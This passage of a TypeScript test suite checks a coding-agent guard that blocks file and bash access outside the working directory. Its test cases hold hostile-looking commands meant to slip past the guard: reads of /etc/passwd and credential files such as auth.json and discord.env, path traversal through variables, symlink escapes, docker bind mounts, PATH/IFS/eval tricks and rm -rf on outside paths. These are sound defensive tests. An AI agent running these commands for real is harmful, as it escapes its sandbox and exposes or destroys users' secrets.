    const { repo, sibling, runBash } = setupSkillFixture();
    const repoName = repo.split("/").pop();
    // Bash treats `\$X` in double quotes and `$X` in single quotes as literal `$X`, never expanding `X`.
    // The scanner must not expand `X` into `../repo/inside.txt` and drop the outside path.
    assert.equal((await runBash(`X=../${repoName}/inside.txt; cat "${sibling}/\\$X"`))?.block, true);
    assert.equal((await runBash(`X=../${repoName}/inside.txt; cat '${sibling}/$X'`))?.block, true);
  });

  it("fails closed when unquoted variable expansion introduces wildcard characters into a skill path", async () => {
    const { runBash } = setupSkillFixture();
    assert.equal((await runBash("P='*'; cat ~/.agents/skills/rex-skill/$P"))?.block, true);
    assert.equal((await runBash("P='?'; cat ~/.agents/skills/rex-skill/escape.p$P"))?.block, true);
    assert.equal((await runBash("P='[e]scape.py'; cat ~/.agents/skills/rex-skill/$P"))?.block, true);
  });

  it("does not re-expand literal variable references stored in a default expression value", async () => {
    const { repo, sibling, runBash } = setupSkillFixture();
    const repoName = repo.split("/").pop();
    // Bash expands `${A:-x}` in a single pass to literal `$B` without re-expanding `B`.
    // The scanner must not substitute `B` into `../repo/inside.txt` and drop the outside path.
    assert.equal(
      (await runBash(`A='$B'; B=../${repoName}/inside.txt; cat "${sibling}/\${A:-x}"`))?.block,
      true,
    );
  });

  it("preserves control characters like U+0001 in bare escaping symlink names", async () => {
    const { repo, sibling, runBash } = setupSkillFixture();
    const ctrlName = "\u0001escape_link";
    symlinkSync(join(sibling, "secret.txt"), join(repo, ctrlName));
    assert.equal((await runBash(`cat '${ctrlName}'`))?.block, true);
    assert.equal((await runBash(`cat "${ctrlName}"`))?.block, true);
  });

  it("blocks Bash process-ID $$ or $! special parameter expansions adjacent to known var names", async () => {
    const { runBash } = setupSkillFixture();
    // `$$HOME` expands to `<pid>HOME` in Bash, never `$` + `$HOME`; scanner must flag dynamic/unresolved.
    assert.equal((await runBash('A=inside.txt; cat "$$A/file"'))?.block, true);
    assert.equal((await runBash('cat "$$/secret"'))?.block, true);
    assert.equal((await runBash('cat "$!/secret"'))?.block, true);
  });
});

describe("bundled pi-orchestrator-config assets and $(...) tokenization (#1807)", () => {
  function setupBundledAssetFixture() {
    const root = makeTempDir("cwd-bundled-assets-");
    const home = join(root, "home");
    const dotfilesPi = join(home, "dotfiles", ".pi");
    const npmPkg = join(dotfilesPi, "agent", "npm", "node_modules", "pi-orchestrator-config");
    const gitPkg = join(dotfilesPi, "agent", "git", "github.com", "myk-org", "pi-config");
    const ghSkillDir = join(dotfilesPi, "agent", "skills", "gh-issues");
    const repo = join(root, "external-repo");
    const sibling = join(root, "sibling");

    mkdirSync(join(npmPkg, "scripts", "statuspage"), { recursive: true });
    mkdirSync(join(npmPkg, "templates"), { recursive: true });
    mkdirSync(join(npmPkg, "docs"), { recursive: true });
    mkdirSync(join(npmPkg, "agents"), { recursive: true });
    mkdirSync(join(npmPkg, "rules"), { recursive: true });
    mkdirSync(join(npmPkg, "prompts"), { recursive: true });
    mkdirSync(join(gitPkg, "scripts", "statuspage"), { recursive: true });
    mkdirSync(ghSkillDir, { recursive: true });
    mkdirSync(join(dotfilesPi, "logs", "orchestrator", "s1"), { recursive: true });
    mkdirSync(join(repo, ".pi", "tmp"), { recursive: true });
    mkdirSync(join(repo, "sub"), { recursive: true });
    mkdirSync(sibling, { recursive: true });

    // Dotfiles-symlinked ~/.pi -> ~/dotfiles/.pi (matches real GNU Stow/dotfiles setups)
    symlinkSync(dotfilesPi, join(home, ".pi"));

    writeFileSync(join(npmPkg, "scripts", "statuspage", "statuspage.py"), "print('ok')\n");
    writeFileSync(join(npmPkg, "scripts", "statuspage", "statuspage_server.py"), "print('ok')\n");
    writeFileSync(join(npmPkg, "scripts", "statuspage", "verify_statuspage.py"), "print('ok')\n");
    writeFileSync(join(npmPkg, "scripts", "pr-retro-collect.mjs"), "console.log('ok');\n");
    writeFileSync(join(npmPkg, "scripts", "diagnostic-report-collect.mjs"), "console.log('ok');\n");
    writeFileSync(join(npmPkg, "scripts", "httpd.py"), "print('8080')\n");
    writeFileSync(join(npmPkg, "scripts", "coms-peer-supervisor.mjs"), "console.log('ok');\n");
    writeFileSync(join(npmPkg, "scripts", "build-extension-uis.sh"), "#!/usr/bin/env bash\necho ok\n");
    writeFileSync(join(npmPkg, "templates", "commit-prompt.md"), "# Commit\n");
    writeFileSync(join(npmPkg, "docs", "configuration.md"), "# Config\n");
    writeFileSync(join(npmPkg, "agents", "github-expert.md"), "# Agent\n");
    writeFileSync(join(npmPkg, "rules", "20-code-review-loop.md"), "# Rule\n");
    writeFileSync(join(npmPkg, "prompts", "release.md"), "# Prompt\n");
    writeFileSync(join(gitPkg, "scripts", "statuspage", "statuspage.py"), "print('git')\n");
    writeFileSync(join(ghSkillDir, "SKILL.md"), "# gh-issues\n");
    writeFileSync(join(ghSkillDir, "tool.sh"), "#!/usr/bin/env bash\necho ok\n");

    writeFileSync(join(repo, "README.md"), "# Repo\n");
    writeFileSync(join(repo, "sub", "README.md"), "# Sub\n");
    writeFileSync(join(repo, "sub", "file.txt"), "hi\n");
    writeFileSync(join(repo, "httpd.py"), "print('fake')\n");

    writeFileSync(join(dotfilesPi, "pi-config-settings.json"), "{}\n");
    writeFileSync(join(dotfilesPi, "agent", "auth.json"), "{\"secret\":true}\n");
    writeFileSync(join(dotfilesPi, "discord.env"), "TOKEN=secret\n");
    writeFileSync(join(dotfilesPi, "logs", "orchestrator", "s1", "main.log"), "secret\n");
    writeFileSync(join(sibling, "secret.txt"), "top-secret\n");
    symlinkSync(join(sibling, "secret.txt"), join(npmPkg, "scripts", "escape.py"));

    const env: NodeJS.ProcessEnv = { HOME: home, PROJECT_TMP_DIR: join(repo, ".pi", "tmp") };
    const runBash = (command: string, customEnv: NodeJS.ProcessEnv = env) =>
      evaluateCwdBoundaryAccess({
        toolName: "bash",
        input: { command },
        cwd: repo,
        mode: "deny",
        homeDir: home,
        env: customEnv,
      });
    return { root, home, dotfilesPi, npmPkg, gitPkg, ghSkillDir, repo, sibling, env, runBash };
  }

  it("matches npm-installed bundled pi-orchestrator-config read/exec subdirs", () => {
    const { home, npmPkg, repo, env } = setupBundledAssetFixture();
    assert.equal(
      isBundledPiConfigAssetPath(
        join(npmPkg, "scripts", "statuspage", "statuspage.py"),
        env,
        home,
        "~/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/statuspage/statuspage.py",
        repo,
      ),
      true,
    );
    assert.equal(
      isBundledPiConfigAssetPath(
        join(npmPkg, "templates", "commit-prompt.md"),
        env,
        home,
        "~/.pi/agent/npm/node_modules/pi-orchestrator-config/templates/commit-prompt.md",
        repo,
      ),
      true,
    );
  });

  it("matches git-installed bundled pi-orchestrator-config read/exec subdirs", () => {
    const { home, gitPkg, repo, env } = setupBundledAssetFixture();
    assert.equal(
      isBundledPiConfigAssetPath(
        join(gitPkg, "scripts", "statuspage", "statuspage.py"),
        env,
        home,
        "~/.pi/agent/git/github.com/myk-org/pi-config/scripts/statuspage/statuspage.py",
        repo,
      ),
      true,
    );
  });

  it("rejects ~/.pi secrets, config files, or logs in isBundledPiConfigAssetPath", () => {
    const { home, dotfilesPi, env } = setupBundledAssetFixture();
    assert.equal(isBundledPiConfigAssetPath(join(dotfilesPi, "agent", "auth.json"), env, home), false);
    assert.equal(isBundledPiConfigAssetPath(join(dotfilesPi, "pi-config-settings.json"), env, home), false);
    assert.equal(isBundledPiConfigAssetPath(join(dotfilesPi, "discord.env"), env, home), false);
    assert.equal(isBundledPiConfigAssetPath(join(dotfilesPi, "logs", "orchestrator", "s1", "main.log"), env, home), false);
  });

  it("rejects escaping file symlinks inside bundled asset dirs", () => {
    const { home, repo, sibling, env } = setupBundledAssetFixture();
    assert.equal(
      isBundledPiConfigAssetPath(
        join(sibling, "secret.txt"),
        env,
        home,
        "~/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/escape.py",
        repo,
      ),
      false,
    );
  });

  it("blocks symlinked bundled asset directories pointing outside the package", async () => {
    const { home, gitPkg, repo, sibling, env, runBash } = setupBundledAssetFixture();
    // Asset-directory boundary symlink: gitPkg/templates -> sibling
    symlinkSync(sibling, join(gitPkg, "templates"));
    assert.equal(
      isBundledPiConfigAssetPath(
        join(sibling, "secret.txt"),
        env,
        home,
        "~/.pi/agent/git/github.com/myk-org/pi-config/templates/secret.txt",
        repo,
      ),
      false,
    );
    for (const [toolName, input] of [
      ["read", { path: "~/.pi/agent/git/github.com/myk-org/pi-config/templates/secret.txt" }],
      ["ls", { path: "~/.pi/agent/git/github.com/myk-org/pi-config/templates" }],
      ["grep", { path: "~/.pi/agent/git/github.com/myk-org/pi-config/templates", pattern: "secret" }],
      ["find", { path: "~/.pi/agent/git/github.com/myk-org/pi-config/templates" }],
    ] as const) {
      assert.equal(
        (
          await evaluateCwdBoundaryAccess({
            toolName,
            input: input as Record<string, unknown>,
            cwd: repo,
            mode: "deny",
            homeDir: home,
            env,
          })
        )?.block,
        true,
        `expected ${toolName} through symlinked asset dir to be blocked`,
      );
    }
    assert.equal(
      (await runBash('cat "$HOME/.pi/agent/git/github.com/myk-org/pi-config/templates/secret.txt"'))?.block,
      true,
    );
  });

  it("blocks symlinked package directories pointing outside the install root", async () => {
    const root = makeTempDir("cwd-bundled-pkg-link-");
    const home = join(root, "home");
    const repo = join(root, "repo");
    const sibling = join(root, "sibling");
    const nodeModules = join(home, ".pi", "agent", "npm", "node_modules");
    mkdirSync(nodeModules, { recursive: true });
    mkdirSync(repo, { recursive: true });
    mkdirSync(join(sibling, "scripts"), { recursive: true });
    writeFileSync(join(sibling, "scripts", "secret.py"), "print('secret')\n");
    symlinkSync(sibling, join(nodeModules, "pi-orchestrator-config"));

    const env: NodeJS.ProcessEnv = { HOME: home };
    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "read",
          input: { path: "~/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/secret.py" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        })
      )?.block,
      true,
    );
  });

  it("allows running bundled pi-orchestrator-config scripts from external repos under deny mode", async () => {
    const { runBash } = setupBundledAssetFixture();
    const cmds = [
      'uv run python3 "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/statuspage/statuspage.py" --repo-path . --out .pi/tmp/statuspage',
      'uv run python3 "${STATUSPAGE_SCRIPTS_DIR:-$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/statuspage}/verify_statuspage.py" --out .pi/tmp/statuspage',
      'node "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/pr-retro-collect.mjs" --pr 42',
      'node "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/diagnostic-report-collect.mjs" --cwd .',
      'node "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/coms-peer-supervisor.mjs" --help',
      'uv run python3 "$HOME/.pi/agent/git/github.com/myk-org/pi-config/scripts/statuspage/statuspage.py" --repo-path .',
      '"$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/build-extension-uis.sh"',
    ];
    for (const cmd of cmds) {
      assert.equal(await runBash(cmd), undefined, `expected allow for: ${cmd}`);
    }
  });

  it("blocks bundled script operands targeting bundled assets or installed skills", async () => {
    const { runBash } = setupBundledAssetFixture();
    const cmds = [
      'uv run python3 "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/statuspage/statuspage_server.py" --lockfile "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/evil.lock"',
      'uv run python3 "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/statuspage/statuspage_server.py" --lockfile="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/evil.lock"',
      'uv run python3 "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/statuspage/statuspage.py" --repo-path "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts"',
      'node "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/pr-retro-collect.mjs" --cwd "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts" --pr 42',
      '"$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/build-extension-uis.sh" "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/target.sh"',
      'uv run python3 "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/statuspage/statuspage_server.py" --lockfile "$HOME/.pi/agent/skills/gh-issues/evil.lock"',
      '"$HOME/.pi/agent/skills/gh-issues/tool.sh" --config "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"',
    ];
    for (const cmd of cmds) {
      assert.equal((await runBash(cmd))?.block, true, `expected block for script operand: ${cmd}`);
    }
  });

  it("allows the shipped file-preview httpd.py workflow with port-dependent log redirects", async () => {
    const { runBash } = setupBundledAssetFixture();
    const shippedPreview = [
      'HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"',
      'PORT=$(uv run python3 "$HTTPD" --find-port)',
      'nohup uv run python3 "$HTTPD" --port "$PORT" --dir .pi/tmp > "${PROJECT_TMP_DIR}/httpd-$PORT.log" 2>&1 &',
      "disown",
      "sleep 0.5",
      'if ! kill -0 $! 2>/dev/null; then echo "Server failed to start:"; cat "${PROJECT_TMP_DIR}/httpd-$PORT.log"; fi',
    ].join("\n");
    assert.equal(await runBash(shippedPreview), undefined);
    assert.equal(
      await runBash(
        'HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT="$(uv run python3 "$HTTPD" --find-port)"',
      ),
      undefined,
    );
  });

  it("blocks dynamic port-style redirects when the variable source or target directory is untrusted", async () => {
    const { repo, sibling, runBash } = setupBundledAssetFixture();
    const cmds = [
      'PORT=$(echo "../../etc/pwn")\necho x > "${PROJECT_TMP_DIR}/httpd-$PORT.log"',
      'PORT=$(uv run python3 ./httpd.py --find-port)\necho x > "${PROJECT_TMP_DIR}/httpd-$PORT.log"',
      'HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT=$(uv run python3 "$HTTPD" --find-port)\necho x > "/tmp/httpd-$PORT.log"',
      'HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT=$(uv run python3 "$HTTPD" --find-port)\necho x > "${PROJECT_TMP_DIR}/$PORT/httpd.log"',
      'HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT=$(uv run python3 "$HTTPD" --find-port)\necho x > "${PROJECT_TMP_DIR}/httpd-${PORT:-/etc/passwd}.log"',
      'PYTHONPATH=. HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT=$(uv run python3 "$HTTPD" --find-port)\necho x > "${PROJECT_TMP_DIR}/httpd-$PORT.log"',
      'HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT=$(uv run python3 "$HTTPD" --find-port)\nread PORT <<< "../../etc/pwn"\necho x > "${PROJECT_TMP_DIR}/httpd-$PORT.log"',
      'HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT=$(python3 "$HTTPD" --find-port)\ndeclare -g PORT=$(printf \'\\056\\056\\057\\056\\056\\057sibling\\057secret\')\necho x > "${PROJECT_TMP_DIR}/httpd-$PORT.log"',
      'HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT=$(python3 "$HTTPD" --find-port)\ntypeset -g PORT=$(printf \'\\056\\056\\057\\056\\056\\057sibling\\057secret\')\necho x > "${PROJECT_TMP_DIR}/httpd-$PORT.log"',
      'HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT=$(python3 "$HTTPD" --find-port)\nbuiltin declare -g PORT="../../sibling/secret"\necho x > "${PROJECT_TMP_DIR}/httpd-$PORT.log"',
      'HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT=$(python3 "$HTTPD" --find-port)\nPORT+="/../../../sibling/secret"\necho x > "${PROJECT_TMP_DIR}/httpd-$PORT.log"',
      'HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT=$(python3 "$HTTPD" --find-port)\nCMD=declare\n$CMD -g PORT="../../sibling/secret"\necho x > "${PROJECT_TMP_DIR}/httpd-$PORT.log"',
      'f() { PORT="../../sibling/secret"; }\nHTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT=$(python3 "$HTTPD" --find-port)\nf\necho x > "${PROJECT_TMP_DIR}/httpd-$PORT.log"',
    ];
    for (const cmd of cmds) {
      assert.equal((await runBash(cmd))?.block, true, `expected block for untrusted dynamic redirect: ${cmd}`);
    }

    // Also fail closed when the target parent directory contains an escaping symlink
    symlinkSync(join(sibling, "secret.txt"), join(repo, ".pi", "tmp", "httpd-8080.log"));
    assert.equal(
      (
        await runBash(
          'HTTPD="$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"\nPORT=$(uv run python3 "$HTTPD" --find-port)\necho x > "${PROJECT_TMP_DIR}/httpd-$PORT.log"',
        )
      )?.block,
      true,
    );
  });

  it("allows local reads using $(basename ...) on in-workspace paths", async () => {
    const { runBash } = setupBundledAssetFixture();
    const cmds = [
      "cat $(basename ./README.md)",
      'cat "$(basename ./sub/README.md)"',
      "cat $(basename -- ./sub/file.txt .txt)",
    ];
    for (const cmd of cmds) {
      assert.equal(await runBash(cmd), undefined, `expected allow for local basename read: ${cmd}`);
    }
  });

  it("blocks $(basename ...) when it references outside paths, traversal, or bare escaping symlinks", async () => {
    const { repo, sibling, runBash } = setupBundledAssetFixture();
    symlinkSync(join(sibling, "secret.txt"), join(repo, "escape_link"));
    writeFileSync(join(repo, "sub", "escape_link"), "decoy\n");
    const cmds = [
      "cat $(basename /etc/hosts)",
      `cat $(basename "${sibling}/secret.txt")`,
      "cat $(basename ./..)",
      "cat $(basename ./sub/escape_link)",
      'cat "$(basename ./sub)/../../sibling/secret.txt"',
      "cat $(echo /etc/hosts)",
      'cat "$(echo /etc/hosts)"',
    ];
    for (const cmd of cmds) {
      assert.equal((await runBash(cmd))?.block, true, `expected block for unsafe substitution: ${cmd}`);
    }
  });

  it("blocks arbitrary outside paths inside $(...) command substitutions", async () => {
    const { sibling, runBash } = setupBundledAssetFixture();
    const cmds = [
      `OUT=$(cat "${sibling}/secret.txt")`,
      `OUT="$(cat "${sibling}/secret.txt")"`,
      `rm -rf "$(printf '%s' '${sibling}/secret.txt')"`,
    ];
    for (const cmd of cmds) {
      assert.equal((await runBash(cmd))?.block, true, `expected block for: ${cmd}`);
    }
  });

  it("allows read-only native tools on bundled pi-orchestrator-config assets", async () => {
    const { home, repo, env } = setupBundledAssetFixture();
    for (const [toolName, input] of [
      ["read", { path: "~/.pi/agent/npm/node_modules/pi-orchestrator-config/templates/commit-prompt.md" }],
      ["read", { path: "~/.pi/agent/npm/node_modules/pi-orchestrator-config/docs/configuration.md" }],
      ["read", { path: "~/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/statuspage/statuspage.py" }],
      ["ls", { path: "~/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts" }],
      ["grep", { path: "~/.pi/agent/npm/node_modules/pi-orchestrator-config/templates", pattern: "Commit" }],
      ["find", { path: "~/.pi/agent/npm/node_modules/pi-orchestrator-config/docs" }],
    ] as const) {
      assert.equal(
        await evaluateCwdBoundaryAccess({
          toolName,
          input: input as Record<string, unknown>,
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        }),
        undefined,
        `expected allow for ${toolName}`,
      );
    }
  });

  it("blocks write tool on bundled pi-orchestrator-config assets", async () => {
    const { home, repo, env } = setupBundledAssetFixture();
    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "write",
          input: { path: "~/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        })
      )?.block,
      true,
    );
  });

  it("blocks edit tool on bundled pi-orchestrator-config assets", async () => {
    const { home, repo, env } = setupBundledAssetFixture();
    assert.equal(
      (
        await evaluateCwdBoundaryAccess({
          toolName: "edit",
          input: { path: "~/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py" },
          cwd: repo,
          mode: "deny",
          homeDir: home,
          env,
        })
      )?.block,
      true,
    );
  });

  it("blocks mutating bash redirections targeting bundled assets", async () => {
    const { runBash } = setupBundledAssetFixture();
    assert.equal(
      (await runBash('echo pwn > "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"'))?.block,
      true,
    );
  });

  it("blocks mutating bash rm targeting bundled assets", async () => {
    const { runBash } = setupBundledAssetFixture();
    assert.equal(
      (await runBash('rm "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/httpd.py"'))?.block,
      true,
    );
  });

  it("blocks bash reads through escaping file symlinks inside bundled asset dirs", async () => {
    const { runBash } = setupBundledAssetFixture();
    assert.equal(
      (await runBash('cat "$HOME/.pi/agent/npm/node_modules/pi-orchestrator-config/scripts/escape.py"'))?.block,
      true,
    );
  });

  it("blocks bash reads of ~/.pi secret or config files", async () => {
    const { runBash } = setupBundledAssetFixture();
    for (const cmd of [
      'cat "$HOME/.pi/agent/auth.json"',
      'cat "$HOME/.pi/pi-config-settings.json"',
      'cat "$HOME/.pi/discord.env"',
    ]) {
      assert.equal((await runBash(cmd))?.block, true, `expected block for: ${cmd}`);
    }
  });
});

describe("safe foreign-exec wrapper variables (#1884)", () => {
  const setupWrapperSandbox = () => {
    const root = makeTempDir("pi-cwd-wrapper-");
    const home = join(root, "home");
    const repo = join(root, "repo");
    mkdirSync(home, { recursive: true });
    mkdirSync(repo, { recursive: true });
    const runBash = (command: string) =>
      evaluateCwdBoundaryAccess({
        toolName: "bash",
        input: { command },
        cwd: repo,
        mode: "deny",
        homeDir: home,
        env: { PI_CODING_AGENT_DIR: join(home, ".pi", "agent") },
      });
    return { home, repo, runBash };
  };

  it("allows dynamic docker wrapper branch command substitution from #1884 repro under deny", async () => {
    const { repo, home, runBash } = setupWrapperSandbox();
    const cmd =
      'HOST=$(hostname); D=$([ "$HOST" = "mediaserver" ] && echo "docker" || echo "docker --context=mediaserver"); ' +
      "$D exec phone-home-sbc tail -n 50 /var/log/3cxsbc/3cxsbc.log";
    const scan = scanBashOutsideCwdTargets(cmd, repo, repo, home);
    assert.equal(scan.targets.length, 0);
    assert.equal(scan.unresolved.length, 0);
    assert.equal(await runBash(cmd), undefined);
  });

  it("allows literal docker wrapper variable under deny", async () => {
    const { runBash } = setupWrapperSandbox();
    assert.equal(
      await runBash('D="docker --context=mediaserver"; $D exec app cat /etc/os-release'),
      undefined,
    );
  });

  it("allows if-else branch docker wrapper variable under deny", async () => {
    const { runBash } = setupWrapperSandbox();
    const cmd =
      'HOST=$(hostname); D=$(if [ "$HOST" = "mediaserver" ]; then echo "docker"; else echo "docker --context=mediaserver"; fi); ' +
      "$D exec app tail -n 20 /var/log/app.log";
    assert.equal(await runBash(cmd), undefined);
  });

  it("allows podman wrapper variable under deny", async () => {
    const { runBash } = setupWrapperSandbox();
    assert.equal(
      await runBash('P="podman --connection=prod"; $P exec app cat /etc/os-release'),
      undefined,
    );
  });

  it("allows kubectl wrapper variable under deny", async () => {
    const { runBash } = setupWrapperSandbox();
    const cmd =
      'K=$([ "$CLUSTER" = "local" ] && echo "kubectl" || echo "kubectl --context=prod -n default"); ' +
      "$K exec pod-a -- cat /etc/os-release";
    assert.equal(await runBash(cmd), undefined);
  });

  it("blocks non-container literal command variable executing outside path", async () => {
    const { runBash } = setupWrapperSandbox();
    assert.equal((await runBash("D=cat; $D exec /etc/passwd"))?.block, true);
  });

  it("blocks mixed branch wrapper combining docker with non-container binary", async () => {
    const { runBash } = setupWrapperSandbox();
    const cmd =
      'HOST=$(hostname); D=$([ "$HOST" = "mediaserver" ] && echo "docker" || echo "cat"); $D exec /etc/passwd';
    assert.equal((await runBash(cmd))?.block, true);
  });

  it("blocks wrapper variable carrying host path global flag", async () => {
    const { repo, home, runBash } = setupWrapperSandbox();
    const cmd = 'D="docker --config=/etc"; $D exec app ls';
    const scan = scanBashOutsideCwdTargets(cmd, repo, repo, home);
    assert.ok(scan.targets.some((t) => t.path === "/etc"));
    assert.equal((await runBash(cmd))?.block, true);
  });

  it("blocks host bind mount through safe docker wrapper variable", async () => {
    const { repo, home, runBash } = setupWrapperSandbox();
    const cmd = 'D="docker --context=mediaserver"; $D run -v /etc:/mnt alpine cat /mnt/passwd';
    const scan = scanBashOutsideCwdTargets(cmd, repo, repo, home);
    assert.ok(scan.targets.some((t) => t.path === "/etc"));
    assert.equal((await runBash(cmd))?.block, true);
  });

  it("blocks container exec after indirect eval mutation invalidates safe wrapper variable", async () => {
    const { runBash } = setupWrapperSandbox();
    const cmd = 'D="docker --context=mediaserver"; eval \'D=cat\'; $D exec app /etc/passwd';
    assert.equal((await runBash(cmd))?.block, true);
  });

  it("blocks short-circuited || conditional wrapper assignment targeting outside path", async () => {
    const { runBash } = setupWrapperSandbox();
    const cmd = "D=cat || D=docker; $D exec /etc/passwd > ./copy";
    assert.equal((await runBash(cmd))?.block, true);
  });

  it("blocks short-circuited && conditional wrapper assignment targeting outside path", async () => {
    const { runBash } = setupWrapperSandbox();
    const cmd = "false && D=docker; $D exec /etc/passwd";
    assert.equal((await runBash(cmd))?.block, true);
  });

  it("blocks if-then conditional wrapper assignment targeting outside path", async () => {
    const { runBash } = setupWrapperSandbox();
    const cmd = "if false; then D=docker; fi; $D exec /etc/passwd";
    assert.equal((await runBash(cmd))?.block, true);
  });

  it("blocks container exec after IFS reassignment invalidates safe wrapper variable", async () => {
    const { runBash } = setupWrapperSandbox();
    const cmd = 'D="docker --context=mediaserver"; IFS=:; $D exec app cat /etc/passwd';
    assert.equal((await runBash(cmd))?.block, true);
  });

  it("blocks wrapper variable assigned in the same segment after PATH hijack", async () => {
    const { runBash } = setupWrapperSandbox();
    const cmd = "PATH=./ D=docker; $D exec app cat /etc/passwd";
    assert.equal((await runBash(cmd))?.block, true);
  });

  it("blocks wrapper variable assigned in the same segment after IFS mutation", async () => {
    const { runBash } = setupWrapperSandbox();
    const cmd = 'IFS=: D="docker --context=mediaserver"; $D exec app cat /etc/passwd';
    assert.equal((await runBash(cmd))?.block, true);
  });
});

describe("cwd-boundary bridged parent allowlist persistence (#1991)", () => {
  it("honors parent-reported persisted result for outside_cwd_allowlist without child double-write", async () => {
    const { repo, sibling, home } = setupSandbox();
    const outsideFile = join(sibling, "secret.txt");
    writeFileSync(outsideFile, "outside-data\n");

    const prevChild = process.env.PI_SUBAGENT_CHILD;
    process.env.PI_SUBAGENT_CHILD = "1";
    const notices: Array<{ msg: string; level: string }> = [];
    let seenKey: string | undefined;
    let seenEntry: string | undefined;
    try {
      const decision = await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: outsideFile },
        cwd: repo,
        mode: "ask",
        homeDir: home,
        allowlists: { outsidePaths: [], outsideSymlinks: [] },
        ui: {
          async select(_title, options, callOpts) {
            seenKey = callOpts?.persistAllowlist?.key;
            seenEntry = callOpts?.persistAllowlist?.options[CWD_CHOICE_ALWAYS_ALLOW_PATH]?.entry;
            assert.ok(options.includes(CWD_CHOICE_ALWAYS_ALLOW_PATH));
            callOpts?.onPersisted?.({ attempted: true, ok: true, scope: "project" });
            return CWD_CHOICE_ALWAYS_ALLOW_PATH;
          },
          notify(msg, level) {
            notices.push({ msg, level });
          },
        },
      });
      assert.equal(decision, undefined);
      assert.equal(seenKey, "outside_cwd_allowlist");
      assert.ok(seenEntry && seenEntry.endsWith("secret.txt"));
      assert.equal(notices.length, 0);
    } finally {
      if (prevChild === undefined) delete process.env.PI_SUBAGENT_CHILD;
      else process.env.PI_SUBAGENT_CHILD = prevChild;
    }
  });

  it("reports parent-reported outside symlink persistence failure as a warning", async () => {
    const { repo, sibling, home } = setupSandbox();
    const outsideFile = join(sibling, "linked.txt");
    writeFileSync(outsideFile, "linked-data\n");
    const linkPath = join(repo, "ext-link");
    symlinkSync(sibling, linkPath);

    const prevChild = process.env.PI_SUBAGENT_CHILD;
    process.env.PI_SUBAGENT_CHILD = "1";
    const notices: Array<{ msg: string; level: string }> = [];
    let seenKey: string | undefined;
    try {
      await evaluateCwdBoundaryAccess({
        toolName: "read",
        input: { path: join(linkPath, "linked.txt") },
        cwd: repo,
        mode: "ask",
        homeDir: home,
        allowlists: { outsidePaths: [], outsideSymlinks: [] },
        ui: {
          async select(_title, options, callOpts) {
            seenKey = callOpts?.persistAllowlist?.key;
            assert.ok(options.includes(CWD_CHOICE_ALWAYS_ALLOW_SYMLINK));
            callOpts?.onPersisted?.({
              attempted: true,
              ok: false,
              error: "cannot verify project settings trust",
            });
            return CWD_CHOICE_ALWAYS_ALLOW_SYMLINK;
          },
          notify(msg, level) {
            notices.push({ msg, level });
          },
        },
      });
      assert.equal(seenKey, "outside_symlinks_cwd_allowlist");
      assert.equal(notices.length, 1);
      assert.equal(notices[0].level, "warning");
      assert.match(notices[0].msg, /cannot verify project settings trust/);
    } finally {
      if (prevChild === undefined) delete process.env.PI_SUBAGENT_CHILD;
      else process.env.PI_SUBAGENT_CHILD = prevChild;
    }
  });

  it("allows outside symlink call once when parent-reported persistence fails", async () => {
    const { repo, sibling, home } = setupSandbox();
    const outsideFile = join(sibling, "linked-once.txt");
    writeFileSync(outsideFile, "linked-data\n");
